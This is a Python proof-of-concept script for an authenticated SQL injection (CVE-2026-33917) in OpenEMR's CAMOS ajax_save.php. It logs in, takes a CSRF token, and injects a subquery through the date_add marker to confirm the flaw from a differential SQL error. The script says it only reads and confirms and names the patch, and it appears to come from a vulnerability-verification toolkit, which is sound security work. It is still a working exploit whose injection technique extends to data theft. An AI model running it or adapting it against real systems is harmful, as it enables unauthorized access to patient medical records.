#!/usr/bin/env python3
"""
CVE-2026-33917 - OpenEMR < 8.0.0.3 Authenticated SQL Injection in CAMOS content_parser
(read/confirm only)

interface/forms/CAMOS/ajax_save.php calls process_commands($_POST['content']) which parses
a /*date_add:: <days> */ marker and concatenates <days> into:
    select date_format(date_add(date, interval <days> day),...) ... from form_encounter ...
via add_escape_custom() (escapes quotes, not arithmetic/subqueries). An authenticated user
can inject SQL through the date_add argument. The endpoint is CSRF-gated; the SQL error
fires in process_commands BEFORE the later formSubmit(), so no row is written.

Confirm (error-based, read-only): a benign /*date_add:: 1 */ returns no error; an injected
subquery referencing a non-existent table is echoed in a SQL preparation error reflecting
our marker. Patch 4d48821 int-casts the days value.

Canonical AMENDER interface: --target --user --password --site --probe-file
Exit: 0 confirmed, 2 not confirmed, 3 env/connection error.
"""
import argparse
import os
import sys

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
try:
    from _amender_lib import session_login, get_csrf
    import requests
except ImportError:
    sys.exit(3)

ENDPOINT = "/interface/forms/CAMOS/ajax_save.php"
MARKER = "amndr_no_such_tbl_x7"


def attempt(sess, base, site, content):
    tok = get_csrf(sess, base, site)
    if not tok:
        return None
    try:
        r = sess.post(base + ENDPOINT, params={"site": site},
                      data={"csrf_token_form": tok, "category": "x", "subcategory": "x",
                            "item": "x", "content": content}, timeout=20, verify=False)
        return r.text
    except requests.RequestException:
        return None


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", required=True)
    ap.add_argument("--user", default="admin")
    ap.add_argument("--password", default="")
    ap.add_argument("--site", default="default")
    ap.add_argument("--probe-file", dest="probe_file", default="")
    args, _ = ap.parse_known_args()

    base = args.target.rstrip("/")
    sess = session_login(base, args.site, args.user, args.password)
    if sess is None:
        print("[-] Login failed - check credentials/site.")
        return 2

    benign = attempt(sess, base, args.site, "note /*date_add:: 1 */ end")
    injected = attempt(sess, base, args.site,
                       "note /*date_add:: 1-(select 1 from %s) */ end" % MARKER)
    if benign is None or injected is None:
        print("[-] No CSRF token / request failed.")
        return 2

    inj_err = ("sql statement failed" in injected.lower() or "query error" in injected.lower()) \
        and MARKER in injected
    ben_err = ("sql statement failed" in benign.lower() or "query error" in benign.lower())

    if inj_err and not ben_err:
        print("[+] CVE-2026-33917 CONFIRMED - SQL injection via CAMOS date_add in ajax_save.php.")
        idx = injected.lower().find("sql statement failed")
        print(injected[idx:idx + 300])
        return 0
    print("[-] Not confirmed (no differential SQL error). injected_head=%r" % injected[:160])
    return 2


if __name__ == "__main__":
    sys.exit(main())
